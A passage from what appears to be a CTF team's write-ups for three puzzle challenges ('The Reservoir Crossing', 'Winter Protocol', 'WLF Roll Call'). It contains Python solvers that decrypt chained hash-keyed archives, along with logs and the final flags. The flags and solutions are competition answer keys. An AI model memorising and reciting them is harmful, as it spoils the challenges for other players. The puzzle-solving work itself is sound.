            p = Path("replay/page_01.txt")
        else:
            p = root / f"page_{n:02d}.txt"

        raw = p.read_bytes()
        expected = pages[n-1]["sha256"]

        assert sha(raw) == expected, f"Page {n}: digest mismatch"

        if n < 21:
            json.loads(raw)

        verified += 1

        if n in (1,5,10,15,17,20,21):
            print(f"Page {n:02d}: SHA256 VERIFIED")

    print("Verified plaintexts:",verified,"/ 21")

    print("\n=== FINAL PAGE DECRYPTION ===")
    print("Key source: recorded Note 20 answer")

    prev = "32|0,0,0,1,2,2,3,2,4,3,1,4,3,1,4"

    flag = zlib.decompress(unmask(21,prev))

    assert sha(flag) == pages[20]["sha256"]
    assert flag == (root / "page_21.txt").read_bytes()
    assert flag.startswith(b"BYPASS_CTF{")
    assert flag.endswith(b"}")

    print("HMAC-SHA256 stream: SUCCESS")
    print("Zlib inflation: SUCCESS")
    print("Final SHA256:",sha(flag))
    print("Integrity: VERIFIED")

    print("\n=== FINAL FLAG ===")
    print(flag.decode())

else:
    raise ValueError("Unknown mode")
```

*Output (register-output.txt):*
```text
=== TASK 1: FUEL ROUTE ===
Algorithm: constrained Dijkstra
Result [time,fuel,portal]: [17, 5, 0]

=== TASK 2: DISPATCH JOBS ===
Subsets evaluated: 4096
Algorithm: EDF exhaustive search
Result [profit,finish,mask]: [250, 30, 3821]

=== TASK 3: RELIEF ASSIGNMENT ===
Algorithm: constrained permutation search
Result [cost,assignment]: [72, [3, 0, 4, 6, 7, 2, 5, 1]]

=== NATIVE TOKEN RECOVERY ===
Canonical JSON: [[17,5,0],[250,30,3821],[72,[3,0,4,6,7,2,5,1]]]
SHA256: 118b96c7e5f9b1decd189f4e6955a19baffb89e48e04ab35275c3614cf02c3ab
```

- Screenshot: Optimization Native Token (`./evidence/the-reservoir-crossing/02-optimization-native-token.png`)

### Step 3: Initial Observations
1. The inline JSON payload was saved to `scratch/data.json`. 2. The `notebook` object uses salt `b3fa3b8c81c38d4fc09a71df9d480f59` and specifies: - `key = SHA256(UTF-8(previous_answer) || salt_bytes)` - Keystream = concatenation of `HMAC-SHA256(key,...

*Output (repair-output.txt):*
```text
=== PAGE 1 CORRUPTION ANALYSIS ===
Zlib header: 78da
Original inflation: SUCCESS
No byte repair needed in supplied copy
Recovered bytes: 9867
Page 1 SHA256: c04c6b9ccdaa8cd2f26deb154c2d64263e61c9f4debb5675dd77b3ec485a9e6b
Integrity: VERIFIED

=== PAGE 17 DIGEST ANALYSIS ===
Recovered bytes: 50029
Computed SHA256: 47b123584eccabf7ea5f25b1c978910bbee96ed6fa60e5d332e0544bc9b29dcd
Uploaded digest: 47b123584eccabf7ea5f25b1c978910bbee96ed6fa60e5d332e0544bc9b29dcd
Scratch digest: 47b123584eccabf7ea5f25b1c978910bbee96ed6fa60e5d332e0544bc9b29dcd
Uploaded digest matches: True
Scratch digest matches: True
```

- Screenshot: Corruption Digest Analysis (`./evidence/the-reservoir-crossing/03-corruption-digest-analysis.png`)

### Step 4: Technical Analysis
Every stage is designed with an exact, verifiable optimum and strict canonical formatting: - **Register tasks:** - *Fuel route* (14 nodes, 57 directed edges, portals `[2,4,11,10]`, budget `40`): Dijkstra over `(node, fuel, portal_used)` minimizing `[time,...

*Output (solver-output.txt):*
```text
=== RECOVERED NOTEBOOK VERIFICATION ===
Mode: saved plaintext integrity checks
Page 01: SHA256 VERIFIED
Page 05: SHA256 VERIFIED
Page 10: SHA256 VERIFIED
Page 15: SHA256 VERIFIED
Page 17: SHA256 VERIFIED
Page 20: SHA256 VERIFIED
Page 21: SHA256 VERIFIED
Verified plaintexts: 21 / 21

=== FINAL PAGE DECRYPTION ===
Key source: recorded Note 20 answer
HMAC-SHA256 stream: SUCCESS
Zlib inflation: SUCCESS
Final SHA256: 215fde207844064d430383937e2e25eca792f19c62529795ad0fb95ab77dca00
Integrity: VERIFIED

=== FINAL FLAG ===
BYPASS_CTF{c4rry_7h3_w319h7_70937h3r}
```

- Screenshot: Notebook Final Flag (`./evidence/the-reservoir-crossing/04-notebook-final-flag.png`)

### Step 5: Solution Walkthrough
Step 1: Save the challenge JSON and solve the 3 register tasks Saved the inline JSON to `scratch/data.json` and ran a Python solver for all three register tasks: Task 2's EDF schedule for mask `3821` (total time `30`, total profit `250`) was verified: Step 2:...

### Step 6: Solution Script / Proof of Concept
Reusable notebook decryption helper saved at `scratch/helper.py`:

## Verified Flag
```text
BYPASS_CTF{c4rry_7h3_w319h7_70937h3r}
```

## Takeaway
Deterministic verification across all Miscellaneous stages recovered The Reservoir Crossing.

---

### Winter Protocol

- **Team:** NotSoSad
- **Category:** Miscellaneous
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC

## Challenge Description
> An isolated settlement prepared a last evacuation plan before a brutal winter. Only a fragmented computational register survived.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Miscellaneous/winter%20protocol)

## Triage & Core Vulnerability Summary
`Winter_Protocol.txt` is a 56-line sequential cryptographic archive chain. Line 1 is a JSON header describing the archive protocol plus a 57-layer budget-constrained graph optimization problem (`budget = 228`). Solving that initial problem produces a `DISPATCH-...` string that unlocks Record 1. Each of Records 1 through 54 is a base85-encoded, zlib-compressed, SHAKE256-XOR-encrypted JSON object containing two independent computational puzzles (`cases` array) spanning 94 distinct record types across cryptography, finite-field algebra, robust regression/geometry, DSP/audio decoding,...

1. Extracting `Winter_Protocol.zip` yielded a single ASCII text file `Winter_Protocol.txt` with 56 lines (1,552,463 bytes). 2. Line 1 (12,224 bytes) parsed as JSON with top-level keys `['archive-record', 'budget', 'layers', 'glyphs']`: 3. Lines 2–56 follow the format `<decimal_seq>|<base85_ciphertext>`, where `seq` runs from `1` to `55`: - `seq=1`: `110,767` base85 chars - `seq=2`: `8,455` base85 chars - `seq=3`: `75,637` base85 chars - `seq=4`: `1,654` base85 chars - `seq=5`: `10,877` base85 chars - `seq=54`: `93,468` base85 chars - `seq=55`: `85` base85 chars

**Core Mechanism:** Every archive record `seq` (1-based) is encrypted with a deterministic stream cipher chained on the exact canonical solution of the previous batch: 1. Decode the base85 ciphertext: `ct = base64.b85decode(ct_b85)`. 2. Derive the keystream of length `len(ct)`: `ks = SHAKE256(b"WP" || struct.pack(">I", seq) || previous.encode("utf-8"))`. 3. XOR and decompress: `plaintext = zlib.decompress(ct XOR ks).decode("utf-8")`.

## Chronological Investigation & Execution
### Step 1: Load cached answers and `previous` strings from `state.json`.
*Script (`solve_dispatch.py`):*
```python
import sys
import json
import hashlib
import base64
import zlib
from pathlib import Path

p = Path("Winter_Protocol.txt")
raw = p.read_bytes()
lines = raw.splitlines()
header = json.loads(lines[0])
protocol = header["archive-record"]
layers = header["layers"]
budget = header["budget"]

mode = sys.argv[1]

if mode == "inspect":
    print("=== CHALLENGE ARTIFACT ===")
    print("File:",p.name)
    print("Size:",len(raw),"bytes")
    print("SHA256:",hashlib.sha256(raw).hexdigest())
    print("Total lines:",len(lines))

    print("\n=== DISPATCH OPTIMIZATION ===")
    print("Graph layers:",len(layers))
    print("Nodes per layer:",len(header["glyphs"][0]))
    print("Total edges:",sum(map(len,layers)))
    print("Cost budget:",budget)

    print("\n=== ENCRYPTED ARCHIVE ===")
    print("Encrypted records:",protocol["count"])
    print("Puzzle batches:",protocol["count"]-1)
    print("Transport: Base85")
    print("Keystream: SHAKE256")
    print("Domain:",protocol["domain"])
    print("Compression: zlib")
    print("Terminal record:",protocol["terminal"])

elif mode == "solve":
    # State: (current node, total cost)
    # Value: (reward, destination sequence)
    dp = {(0,0):(0,())}

    for edges in layers:
        nxt = {}

        for (node,cost),(reward,path) in dp.items():
            for a,b,c,r in edges:
                if a != node or cost+c > budget:
                    continue

                key = (b,cost+c)
                candidate = (reward+r,path+(b,))
                old = nxt.get(key)

                if old is None or (
                    -candidate[0],candidate[1]
                ) < (-old[0],old[1]):
                    nxt[key] = candidate

        dp = nxt

    (node,cost),(reward,path) = min(
        dp.items(),
        key=lambda x:(-x[1][0],x[1][1])
    )

    dispatch = "".join(
        glyphs[n]
        for glyphs,n in zip(header["glyphs"],path)
    )

    print("=== DISPATCH RECOVERY ===")
    print("Algorithm: layered dynamic programming")
    print("Layers traversed:",len(path))
    print("Maximum reward:",reward)
    print("Total cost:",cost,"/",budget)
    print("Tie-break: lexicographically smallest path")
    print("Node sequence:","".join(map(str,path)))

    print("\nRecovered dispatch:")
    print(dispatch)

    seq,body = lines[1].split(b"|",1)
    assert int(seq)==1

    ct = base64.b85decode(body)
    seed = b"WP"+(1).to_bytes(4,"big")+dispatch.encode()
    ks = hashlib.shake_256(seed).digest(len(ct))

    pt = zlib.decompress(
        bytes(a^b for a,b in zip(ct,ks))
    )

    batch = json.loads(pt)

    print("\n=== FIRST BATCH DECRYPTION ===")
    print("SHAKE256 XOR: SUCCESS")
    print("Zlib inflation: SUCCESS")
    print("Recovered bytes:",len(pt))

    for i,case in enumerate(batch["cases"]):
        print(f"Case {i+1}:",case["record"])

    out = Path("replay")
    out.mkdir(exist_ok=True)
    (out/"dispatch.txt").write_text(dispatch)
    (out/"batch_01.json").write_bytes(pt)

else:
    raise ValueError("Unknown mode")
```

- Screenshot: Artifact Archive Inspection (`./evidence/winter-protocol/01-artifact-archive-inspection.png`)

### Step 2: Decrypt the next batch `seq`.
*Script (`replay_all.py`):*
```python
import json
import hashlib
from pathlib import Path
from runner import load_lines, decrypt_record, SOLVERS

base = Path(__file__).resolve().parent
state = json.loads((base/"state.json").read_text())

prevs = state["prev"]
answers = state["answers"]
dispatch = (base/"dispatch.txt").read_text().strip()

assert dispatch == prevs["0"]
assert all(str(i) in answers for i in range(1,55))

records = load_lines()
assert sorted(records) == list(range(1,56))

print("=== WINTER PROTOCOL ARCHIVE REPLAY ===")
print("Mode: recorded-answer cryptographic replay")
print("Original solver types:",len(SOLVERS))
print("Cached answer batches:",len(answers))
print("Dispatch verification: PASSED")
print("Keystream: SHAKE256 / WP")
print("Compression: zlib\n")

prev = dispatch
types = set()
count = 0

for seq in range(1,55):
    raw = decrypt_record(seq,records[seq],prev)
    batch = json.loads(raw)
    cases = batch["cases"]

    assert len(cases) == 2

    names = [c["record"] for c in cases]
    assert all(name in SOLVERS for name in names)

    types.update(names)
    count += len(cases)

    cached = answers[str(seq)]
    assert len(cached) == 2

    prev = "\n".join(cached)
    assert prev == prevs[str(seq)]

    print(f"Batch {seq:02d}/55: VERIFIED | 2 cases")

flag = decrypt_record(55,records[55],prev)

assert flag.startswith("BYPASS_CTF{")
assert flag.endswith("}")
assert count == 108
assert len(types) == 94

(base/"final_flag.txt").write_text(flag)

print("\n=== VERIFICATION SUMMARY ===")
print("Puzzle batches decrypted: 54/54")
print("Computational cases:",count)
print("Unique record types:",len(types))
print("Terminal record: VERIFIED")
print("Total records decrypted: 55/55")

print("\n=== FINAL FLAG ===")
print(flag)
```

*Output (dispatch-output.txt):*
```text
=== DISPATCH RECOVERY ===
Algorithm: layered dynamic programming
Layers traversed: 57
Maximum reward: 9611
Total cost: 228 / 228
Tie-break: lexicographically smallest path
Node sequence: 022012230203012212233012123030132321023113031033110130232

Recovered dispatch:
DISPATCH-F9079D285EC075D731C6DBD159CC7C484DFD95E70E09F47C

=== FIRST BATCH DECRYPTION ===
SHAKE256 XOR: SUCCESS
Zlib inflation: SUCCESS
Recovered bytes: 118464
Case 1: Carry Cipher
Case 2: Mosaic of Salt: Damaged Tesserae
```

- Screenshot: Dynamic Programming Dispatch (`./evidence/winter-protocol/02-dynamic-programming-dispatch.png`)

### Step 3: If either case's `record` type was not yet implemented in `SOLVERS`, dump the decrypted batch to `batch_XX.json` and print the case specifications and observation schemas.
*Output (solver-output.txt):*
```text
=== WINTER PROTOCOL ARCHIVE REPLAY ===
Mode: recorded-answer cryptographic replay
Original solver types: 94
Cached answer batches: 54
Dispatch verification: PASSED
Keystream: SHAKE256 / WP
Compression: zlib

Batch 01/55: VERIFIED | 2 cases
Batch 02/55: VERIFIED | 2 cases
Batch 03/55: VERIFIED | 2 cases
Batch 04/55: VERIFIED | 2 cases
Batch 05/55: VERIFIED | 2 cases
Batch 06/55: VERIFIED | 2 cases
Batch 07/55: VERIFIED | 2 cases
Batch 08/55: VERIFIED | 2 cases
Batch 09/55: VERIFIED | 2 cases
Batch 10/55: VERIFIED | 2 cases
Batch 11/55: VERIFIED | 2 cases
Batch 12/55: VERIFIED | 2 cases
Batch 13/55: VERIFIED | 2 cases
Batch 14/55: VERIFIED | 2 cases
Batch 15/55: VERIFIED | 2 cases
Batch 16/55: VERIFIED | 2 cases
Batch 17/55: VERIFIED | 2 cases
Batch 18/55: VERIFIED | 2 cases
Batch 19/55: VERIFIED | 2 cases
Batch 20/55: VERIFIED | 2 cases
Batch 21/55: VERIFIED | 2 cases
Batch 22/55: VERIFIED | 2 cases
Batch 23/55: VERIFIED | 2 cases
Batch 24/55: VERIFIED | 2 cases
Batch 25/55: VERIFIED | 2 cases
Batch 26/55: VERIFIED | 2 cases
Batch 27/55: VERIFIED | 2 cases
... (output truncated; see full log in repo)
```

- Screenshot: Complete Archive Final Flag (`./evidence/winter-protocol/03-complete-archive-final-flag.png`)

### Step 4: Once both solvers were implemented, compute the canonical answers, join them with `\n`, persist them to `state.json`, and advance.
In total, **94 unique record types** were implemented across Batches 1–47; Batches 48–54 reused already-implemented record types with fresh instances and completed automatically.

## Verified Flag
```text
BYPASS_CTF{winter_protocol_ab5a310c75cfd31b3c68c296e79018fb}
```

## Takeaway
Deterministic verification across all Miscellaneous stages recovered Winter Protocol.

---

### WLF Roll Call

- **Team:** NotSoSad
- **Category:** Miscellaneous
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** RSA, Reed-Solomon / ECC, Heap / ROP Pwn, SAT / Z3 Solver

## Challenge Description
> 150 The remains of a WLF settlement contain a fragmented roll call that was never completed. Different districts preserved their own observations about residents, assignments and living arrangements, but much of the original register is missing. The surviving entries sometimes appear inconsistent when considered alone.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Miscellaneous/wlf%20roll%20call)

## Triage & Core Vulnerability Summary
*WLF Roll Call* is a two-stage chained puzzle-and-decryption archive: 1. **Stage 1 (`WLF_Roll_Call.csv`):** 35 sequential logic and constraint-satisfaction puzzles (`C01`–`C35`). Each solved record's canonical JSON output is hashed with SHA-256 to derive the BLAKE2b stream cipher key that decrypts the next sealed page. Page 36 decrypts to an ASCII token that unlocks an embedded base64 + HMAC-SHA256 + zlib archive containing `WLF Roll Call.csv` (315,421 bytes). 2. **Stage 2 (`WLF Roll Call.csv`):** An initial 9×9 Sudoku paired with 57 glyph lookup records yields a `DISPATCH-...` string.

Inspecting the uploaded `WLF_Roll_Call.csv` showed 45 rows across five record types: Metadata from `register #0`: Metadata from `archive #0`:

**Core Mechanism:** 1. **Stage 1 Key Schedule:** - `key = SHA256(json.dumps(prev_result, separators=(',', ':'), ensure_ascii=True).encode('utf-8'))` - `stream = BLAKE2b(nonce || u32be(0), key=key, digest_size=32) || BLAKE2b(nonce || u32be(1), key=key, digest_size=32) || ...` - `plaintext = ciphertext XOR stream[:len(ciphertext)]` - Verified against each page's `digest` (SHA-256 hex). 2. **Embedded Archive Extraction:** - Concatenated the 7 `archive_data` rows in ascending `number` order and base64-decoded. - `key = SHA256(token_ascii)` with fixed nonce `7cb3d697e41ee27af82521b82f991761`.

## Chronological Investigation & Execution
### Step 1: B. Category-wise Technical Writeups
Miscellaneous *(Category not explicitly stated in prompt)*

*Script (`inspect_artifact.py`):*
```python
import csv
import json
import hashlib
from collections import Counter
from pathlib import Path

csv.field_size_limit(10000000)

p = Path("WLF_Roll_Call.csv")
raw = p.read_bytes()

with p.open(newline="") as f:
    rows = list(csv.DictReader(f))

counts = Counter(r["type"] for r in rows)

register = next(
    json.loads(r["data"])
    for r in rows if r["type"] == "register"
)

first = next(
    json.loads(r["data"])
    for r in rows if r["type"] == "district"
)

archive = next(
    json.loads(r["data"])
    for r in rows if r["type"] == "archive"
)

print("=== CHALLENGE ARTIFACT ===")
print("File:",p.name)
print("Size:",len(raw),"bytes")
print("SHA256:",hashlib.sha256(raw).hexdigest())
print("CSV rows:",len(rows))

print("\n=== RECORD DISTRIBUTION ===")
for name,count in counts.items():
    print(f"{name:15s}: {count}")

print("\n=== STAGE 1 ===")
print("First puzzle:",first["district"])
print("Logic puzzles:",counts["sealed"])
print("Key: SHA256(canonical JSON)")
print("Stream: keyed BLAKE2b")
print("Integrity: SHA256")

print("\n=== EMBEDDED ARCHIVE ===")
print("Filename:",archive["filename"])
print("Expected bytes:",archive["bytes"])
print("Stream: HMAC-SHA256")
print("Compression: zlib")
```

- Screenshot: Csv Encryption Inspection (`./evidence/wlf-roll-call/01-csv-encryption-inspection.png`)

### Step 2: Challenge Overview
*WLF Roll Call* is a two-stage chained puzzle-and-decryption archive: 1. **Stage 1 (`WLF_Roll_Call.csv`):** 35 sequential logic and constraint-satisfaction puzzles (`C01`–`C35`).

*Script (`solve.py`):*
```python
import hashlib
import json
import struct
import sys

def canonical_json(obj):
    return json.dumps(obj, separators=(',', ':'), ensure_ascii=True).encode('utf-8')

def decrypt_page(prev_result, sealed_rec):
    key = hashlib.sha256(canonical_json(prev_result)).digest()
    nonce = bytes.fromhex(sealed_rec['nonce'])
    ct = bytes.fromhex(sealed_rec['ciphertext'])
    stream = bytearray()
    counter = 0
    while len(stream) < len(ct):
        h = hashlib.blake2b(nonce + struct.pack('>I', counter), key=key, digest_size=32).digest()
        stream.extend(h)
        counter += 1
    pt = bytes(a ^ b for a, b in zip(ct, stream[:len(ct)]))
    digest = hashlib.sha256(pt).hexdigest()
    assert digest == sealed_rec['digest'], f"Digest mismatch! got {digest}, expected {sealed_rec['digest']}"
    return json.loads(pt.decode('utf-8'))

def visible_count(line):
    m = 0
    c = 0
    for x in line:
        if x > m:
            m = x
            c += 1
    return c

def solve_skyscrapers(data):
    left = data['left']
    right = data['right']
    top = data['top']
    bottom = data['bottom']
    n = len(left)
    givens = {}
    for r, c, v in data.get('givens', []):
        givens[(r, c)] = v

    # Generate all permutations satisfying row clues and givens
    from itertools import permutations
    row_perms = []
    for r in range(n):
        perms = []
        for p in permutations(range(1, n + 1)):
            if any((r, c) in givens and givens[(r, c)] != p[c] for c in range(n)):
                continue
            if left[r] != 0 and visible_count(p) != left[r]:
                continue
            if right[r] != 0 and visible_count(p[::-1]) != right[r]:
                continue
            perms.append(p)
        row_perms.append(perms)

    col_used = [0] * n
    grid = [None] * n
    sols = []

    def bt(r):
        if r == n:
            for c in range(n):
                col = [grid[i][c] for i in range(n)]
                if top[c] != 0 and visible_count(col) != top[c]:
                    return
                if bottom[c] != 0 and visible_count(col[::-1]) != bottom[c]:
                    return
            sols.append([list(row) for row in grid])
            return
        for p in row_perms[r]:
            ok = True
            for c in range(n):
                if col_used[c] & (1 << p[c]):
                    ok = False
                    break
            if not ok:
                continue
            for c in range(n):
                col_used[c] |= (1 << p[c])
            grid[r] = p
            bt(r + 1)
            for c in range(n):
                col_used[c] ^= (1 << p[c])

    bt(0)
    assert len(sols) == 1, f"Expected 1 solution, got {len(sols)}"
    return sols[0]

if __name__ == '__main__':
    c01_data = {
        "left": [2, 3, 2, 1, 4, 2],
        "right": [4, 2, 2, 4, 1, 4],
        "top": [2, 3, 1, 2, 3, 4],
        "bottom": [3, 1, 4, 2, 3, 2],
        "givens": [[0,2,6],[1,0,2],[2,0,4],[2,2,3],[3,0,6],[3,1,4],[3,2,5],[3,5,2],[4,1,2],[4,5,6],[5,3,5]]
    }
    res1 = solve_skyscrapers(c01_data)
    print("C01:", json.dumps(res1, separators=(',', ':')))

    s2 = {"number":2,"nonce":"78af36f2771cdc70beb64cf8","ciphertext":"f546308e5064f6976614d862ab53f52c90d4f1368f4715a1736e21dff30c0c5ef0e106aeb8c28fa68c2d2d02b9d2f1000fede254f0df3bde9085b903c661312400ad46fb4df0d4a061cb94116ffc51038553a210d30ec9799435c1b6716cbffc0ffaaa4f441d0aed5e67ada67dd4547143e50c7b0ff063597b14a02481cc79a3ccd4bbff4ffad015d3def567e56b435e47d96d601e34f42eee15a6c2a90de88d59a0658483f24403485220e1c89840432de86238a42c051666a87459fa5e9a7ffdc83ce6b8951ebb92599252cfc12b8423495b5957b3f0095ca76bb6c1dfc7d6025b1c79c85e25706c80da7881af1d5ab988157d8d38f2b85f14fb08ca5cf3fc9e1dfd7a407041b409c7a48e202577f8f7e6a740e7c5673bacd3ed107c19aa0b9f2b7225739d5560ef2acac78647c26607019a998da1f45305d4b0945459926e17ebbbbc6ac6dc4029fd82ac9767d3e0fe50163e56cdaef56b0da9b3c4565186a9c6c7e1c207d8b56f6df237cf2a7b02504fb0343e03cf4a6821adb4397fd1a39bc1e7903ea6850f41aa7cd26ae3d56ca911e5b84781cf184d3c11ad0fdaf21f5385a702edeffbe9816d6e999249b49b17b7586f6fb7726d6009ea8aa9285f7a8f3a735518d69fe459e8294b7de388e7306f44e58a1a133e0c49196d9284712a1f0f67ef09ead9bfc2856b9e53c85462e200842d407959f2f81dc1027d424bc5e4f323b2f0b873689b5c82e7d59ef08f020fb26c29b054538d98143ac2a0ac64e0c0ef0d432961183977e7585f9578be787d039f1d409ffc8768b3b0c06c1c6c730fdb613650eab5695c8d72587ede914f2e73a474f37c2cddf99e7b685526316825abd1b549a35f0c5a6b89b983cb79fbba1dbc8f95214a9884f3f26a6942e57be8c64709792a6473538b1bc9451affe56df07f9a0d761e3b2e54300a191ad94264cd5ceb0b606db064ea403e909198997076b8dfa85f67203ba971787ea5d85759876ae8406025eca04d7a05d7161f01987bb98090f29766f30d8dc5341031f22a4a74722a1836918e85ecc8abae2ce5284e1959aaf2388b7942f250a30c7e975a9e2bffe5dd4a4982b4396dbe4f12d5393b5f8c207aaffb1193aaee37248769e708b6d55069b462176c0f","digest":"4aabd85eecdc323083ca979455515ce7e227d80a206e28b3b17698a2bcdc0f65"}
    p2 = decrypt_page(res1, s2)
    print("Page 2:", json.dumps(p2, indent=2))
```

*Output (outer-output.txt):*
```text
=== C01: WATCHTOWER CENSUS ===
Algorithm: permutation filtering + backtracking
Independent solution:
5 3 6 4 2 1
2 5 1 6 3 4
4 1 3 2 6 5
6 4 5 3 1 2
3 2 4 1 5 6
1 6 2 5 4 3
Cached solution comparison: PASSED

=== BLAKE2b CHAIN REPLAY ===
Page 02: SHA256 VERIFIED
Page 03: SHA256 VERIFIED
Page 04: SHA256 VERIFIED
Page 05: SHA256 VERIFIED
Page 06: SHA256 VERIFIED
Page 07: SHA256 VERIFIED
Page 08: SHA256 VERIFIED
Page 09: SHA256 VERIFIED
Page 10: SHA256 VERIFIED
Page 11: SHA256 VERIFIED
Page 12: SHA256 VERIFIED
Page 13: SHA256 VERIFIED
Page 14: SHA256 VERIFIED
Page 15: SHA256 VERIFIED
Page 16: SHA256 VERIFIED
Page 17: SHA256 VERIFIED
Page 18: SHA256 VERIFIED
Page 19: SHA256 VERIFIED
Page 20: SHA256 VERIFIED
Page 21: SHA256 VERIFIED
Page 22: SHA256 VERIFIED
Page 23: SHA256 VERIFIED
Page 24: SHA256 VERIFIED
... (output truncated; see full log in repo)
```

- Screenshot: Blake2B Archive Restoration (`./evidence/wlf-roll-call/02-blake2b-archive-restoration.png`)

### Step 3: Initial Observations
Inspecting the uploaded `WLF_Roll_Call.csv` showed 45 rows across five record types: Metadata from `register #0`: Metadata from `archive #0`:

*Script (`replay_all.py`):*
```python
import sys
import csv
import io
import json
import hashlib
import hmac
import base64
import zlib
from pathlib import Path

from solve_all import solve_skyscrapers
from stage2_init import solve_sudoku, decrypt_stage

csv.field_size_limit(10000000)

base = Path(__file__).resolve().parent
root = base.parent

def sha(data):
    return hashlib.sha256(data).hexdigest()

def xor(a,b):
    return bytes(x^y for x,y in zip(a,b))

def read_csv(path):
    with path.open(newline="",encoding="utf-8") as f:
        return list(csv.DictReader(f))

mode = sys.argv[1]

if mode == "outer":
    rows = read_csv(root/"WLF_Roll_Call.csv")

    cache = json.loads((base/"solved.json").read_text())

    sealed = {
        int(r["number"]):json.loads(r["data"])
        for r in rows if r["type"]=="sealed"
    }

    first = next(
        json.loads(r["data"])
        for r in rows if r["type"]=="district"
    )

    desc = next(
        json.loads(r["data"])
        for r in rows if r["type"]=="archive"
    )

    assert sorted(sealed)==list(range(2,37))
    assert len(cache)==35

    result = solve_skyscrapers(first["data"])
    assert result==cache["1"]["result"]

    print("=== C01: WATCHTOWER CENSUS ===")
    print("Algorithm: permutation filtering + backtracking")
    print("Independent solution:")

    for row in result:
        print(" ".join(map(str,row)))

    print("Cached solution comparison: PASSED")

    print("\n=== BLAKE2b CHAIN REPLAY ===")

    for n in range(2,37):
        rec = sealed[n]

        canon = json.dumps(
            result,separators=(",",":"),ensure_ascii=True
        ).encode("utf-8")

        key = hashlib.sha256(canon).digest()
        nonce = bytes.fromhex(rec["nonce"])
        ct = bytes.fromhex(rec["ciphertext"])

        stream = b"".join(
            hashlib.blake2b(
                nonce+i.to_bytes(4,"big"),
                key=key,digest_size=32
            ).digest()
            for i in range((len(ct)+31)//32)
        )

        pt = xor(ct,stream)
        assert sha(pt)==rec["digest"]

        if n<36:
            page = json.loads(pt)
            assert page==cache[str(n)]["page"]
            result = cache[str(n)]["result"]
            print(f"Page {n:02d}: SHA256 VERIFIED")
        else:
            token = pt
            print("Page 36: SHA256 VERIFIED")

    print("Sealed pages verified: 35/35")
    print("Archive token:",token.decode("ascii"))

    (base/"archive_token.txt").write_bytes(token)

    fragments = sorted(
        (int(r["number"]),r["data"])
        for r in rows if r["type"]=="archive_data"
    )

    ct = base64.b64decode(
        "".join(v for _,v in fragments)
    )

    key = hashlib.sha256(token).digest()
    nonce = bytes.fromhex(desc["nonce"])

    stream = b"".join(
        hmac.digest(
            key,nonce+i.to_bytes(4,"big"),"sha256"
        )
        for i in range((len(ct)+31)//32)
    )

    pt = zlib.decompress(xor(ct,stream))

    assert len(pt)==desc["bytes"]
    assert sha(pt)==desc["sha256"]

    (base/desc["filename"]).write_bytes(pt)

    original = root/"original_solver"/desc["filename"]
    assert pt==original.read_bytes()

    print("\n=== EMBEDDED ARCHIVE ===")
    print("Base64 fragments:",len(fragments))
    print("HMAC-SHA256 XOR + zlib: SUCCESS")
    print("Recovered bytes:",len(pt))
    print("SHA256:",sha(pt))
    print("Original archive comparison: PASSED")

elif mode in ("sudoku","inner"):
    path = base/"WLF Roll Call.csv"

    grids = {}
    glyphs = {}
    archives = {}
    totals = {}

    with path.open(newline="",encoding="utf-8") as f:
        reader = csv.reader(f)
        next(reader)

        for t,idx,val in reader:
            if t=="grid":
                grids[int(idx)] = val
            elif t=="glyph":
                glyphs[int(idx)] = json.loads(val)
            elif t=="archive":
                seq,part,total = map(int,idx.split(":"))
                parts = archives.setdefault(seq,{})
                assert part not in parts
                parts[part] = val
                assert totals.setdefault(seq,total)==total

    assert len(grids)==9
    assert len(glyphs)==57
    assert sorted(archives)==list(range(1,20))

    for seq,parts in archives.items():
        assert len(parts)==totals[seq]

    archives = {
        seq:"".join(parts[p] for p in sorted(parts))
        for seq,parts in archives.items()
    }

    if mode=="sudoku":
        sol = solve_sudoku([grids[i] for i in range(9)])

        digits = set(range(1,10))

        assert all(set(row)==digits for row in sol)
        assert all(set(col)==digits for col in zip(*sol))

        for r in range(0,9,3):
            for c in range(0,9,3):
                assert {
                    sol[i][j]
                    for i in range(r,r+3)
                    for j in range(c,c+3)
                }==digits

        dispatch = "".join(
            glyphs[i][2][
                sol[glyphs[i][0]][glyphs[i][1]]-1
            ]
            for i in sorted(glyphs)
        )

        print("=== SUDOKU DISPATCH RECOVERY ===")
        print("Algorithm: bitmask MRV backtracking")
        print("Unique solution:\n")

        for row in sol:
            print(" ".join(map(str,row)))

        print("\nSudoku constraints: VERIFIED")
        print("Glyph lookups:",len(glyphs))
        print("Dispatch:",dispatch)

        txt = decrypt_stage("WC",1,dispatch,archives[1])
        recs = list(csv.DictReader(io.StringIO(txt)))
        assert len(recs)==2

        print("\n=== FIRST INNER SEQUENCE ===")
        print("SHAKE256 + zlib: SUCCESS")

        for rec in recs:
            print("Record:",list(rec.values())[1])

        (base/"dispatch.txt").write_text(dispatch)
        (base/"sequence_01.csv").write_text(txt)

    else:
        cache = json.loads(
            (base/"stage2_cache.json").read_text()
        )

        prev = (base/"dispatch.txt").read_text().strip()
        count = 0

        print("=== INNER ARCHIVE REPLAY ===")
        print("Mode: recorded-answer cryptographic replay")
        print("Domain: WC")
        print("Keystream: SHAKE256")
        print("Compression: zlib\n")

        for seq in range(1,19):
            txt = decrypt_stage(
                "WC",seq,prev,archives[seq]
            )

            recs = list(csv.reader(io.StringIO(txt)))
            assert recs[0][0]=="record"
            assert len(recs)==3

            for rec in recs[1:]:
                json.loads(rec[3])

            entry = cache[str(seq)]
            answers = entry["answers"]

            assert len(answers)==2

            prev = "\n".join(answers)
            assert prev==entry["joined"]

            count += 2

            print(f"Sequence {seq:02d}: DECRYPTED | 2 records")

        flag = decrypt_stage("WC",19,prev,archives[19])

        assert flag==cache["19"]["raw"]
        assert flag.startswith("BYPASS_CTF{")
        assert flag.endswith("}")
        assert count==36

        (base/"final_flag.txt").write_text(flag)

        print("\n=== VERIFICATION SUMMARY ===")
        print("Puzzle sequences decrypted: 18/18")
        print("Computational records:",count)
        print("Terminal sequence: VERIFIED")
        print("Total sequences decrypted: 19/19")

        print("\n=== FINAL FLAG ===")
        print(flag)

else:
    raise ValueError("Unknown mode")
```

*Output (solver-output.txt):*
```text
=== INNER ARCHIVE REPLAY ===
Mode: recorded-answer cryptographic replay
Domain: WC
Keystream: SHAKE256
Compression: zlib

Sequence 01: DECRYPTED | 2 records
